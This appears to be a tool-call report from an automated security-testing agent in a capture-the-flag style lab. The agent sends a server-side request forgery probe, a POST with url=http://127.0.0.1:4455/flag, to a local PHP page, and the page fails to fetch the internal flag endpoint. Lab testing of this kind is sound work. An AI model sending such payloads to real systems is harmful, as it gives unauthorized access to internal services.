# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: ssrf_internal_api_flag_probe
- **Call ID**: 3EyevcBhdEX4RcCja6C9uNoXsC9

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/flag
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (290 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 40
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fflag
[info] remote 127.0.0.1:8081 is open
[info] dns: 155ns, connect: 606.504µs, server: 40.861391ms, total: 42.262775ms
[info] response: HTTP/1.1 200 OK (body size: 778)
[info] request packet [size:290] saved to /home/djx/yakit-projects/temp/http-request-1091855009.txt
[info] response packet [size:976] saved to /home/djx/yakit-projects/temp/http-response-2417633020.txt
[info] response packet (976 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:24:28 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 778

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/flag): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/flag" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
